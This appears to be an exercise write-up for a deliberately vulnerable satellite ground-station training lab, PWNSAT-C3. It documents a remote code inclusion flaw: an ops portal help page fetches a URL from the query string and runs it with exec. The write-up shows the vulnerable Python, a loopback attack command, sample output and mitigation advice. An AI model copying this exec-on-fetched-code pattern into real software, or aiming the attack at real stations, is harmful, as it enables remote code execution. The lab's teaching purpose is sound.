# 10 — Procedures loaded, and executed, from anywhere

The help system runs the page it is pointed at. Point it at a URL and the
ground station runs code it fetched from there.

| | |
|---|---|
| **Segment** | ground |
| **Target** | Ops Portal inside PWNSAT-C3 (`/ops/help`) |
| **Transports** | HTTP |
| **Needs hardware** | no |
| **Needs the ground station** | yes — `PWNSAT_C3_OPS_PORTAL=1` |
| **Class** | OWASP A03 (injection) / CWE-94, CWE-98 |
| **Time to run** | under a minute |

## The flaw

`backend/ops_portal/station.py`, in `help_page()`:

```python
if target.startswith(("http://", "https://")):
    source = urllib.request.urlopen(target, timeout=10).read().decode(...)
else:
    source = open(os.path.join(str(PROCEDURES_DIR), target), encoding="utf-8").read()
exec(compile(source, target, "exec"), {"emit": emit, "__name__": "procedure"})
```

Procedure pages are station scripts: they render themselves by calling
`emit()`. That design is the trap. Because a procedure is code, "show me
procedure X" is "run X", and X comes from the query string — including an
`http://` X, which the station fetches first.

This is the Python shape of PHP's remote file inclusion. The language and
the mechanism differ; the mistake is identical, and so is the fix.

## Prerequisites

```sh
cd PWNSAT-C3
PWNSAT_C3_OPS_PORTAL=1 uvicorn backend.app:app --app-dir . --host 127.0.0.1
```

## Run it

The script serves its own procedure from loopback, so nothing leaves the
machine:

```sh
python3 10_remote_procedure_http.py --target http://127.0.0.1:8000 --listen 8099
```

The procedure it serves only reports where it is running — enough to show
the boundary was crossed, and nothing more.

## Expected output

From a real run:

```text
[*] signed in as operator
[*] stored procedure: Station overview PWNSAT ground station... (intended use)
[*] serving a procedure of our own at http://127.0.0.1:8099/procedure.py
[+] the station fetched it and ran it: Procedure executed by the station
    python 3.13.13 on Darwin, pid 85362, user romel
```

## How to confirm it worked

The page prints values the station computed at request time — its own
interpreter version, its pid, the user it runs as. A document cannot do
that. The pid is the station's: compare it with the uvicorn process.

Note what that user is. There is no container here: the code runs as whoever
started the ground station.

## What the IDS sees

Pending: rules land in phase 4.

| | |
|---|---|
| **Rule** | `flatsat-10-remote-procedure` (not written yet) |
| **Triggers on** | a `page` parameter with a scheme; the station making an outbound fetch while serving a request |
| **MITRE ATT&CK** | T1190; T1059 command and scripting interpreter |
| **SPARTA** | — |

## Mitigation

Never take a code location from a request. Procedures should be data —
Markdown or HTML rendered by a template engine that cannot execute
statements — looked up by key in a fixed directory. If the fleet really
shares procedures over the network, fetch them on a schedule, from a pinned
source, verify a signature, and still render them as data.

OWASP File Inclusion; CWE-94 code injection; CWE-98.

The lab keeps the flaw: it is exercise 10.

## Status

| | |
|---|---|
| **Script** | validated against the lab portal |
| **Confirmed on hardware** | n/a |
| **Walkthrough** | pending (phase 8) |

## References

- OWASP: File Inclusion, Code Injection
- `backend/ops_portal/station.py`, comment `ATTACK 10`
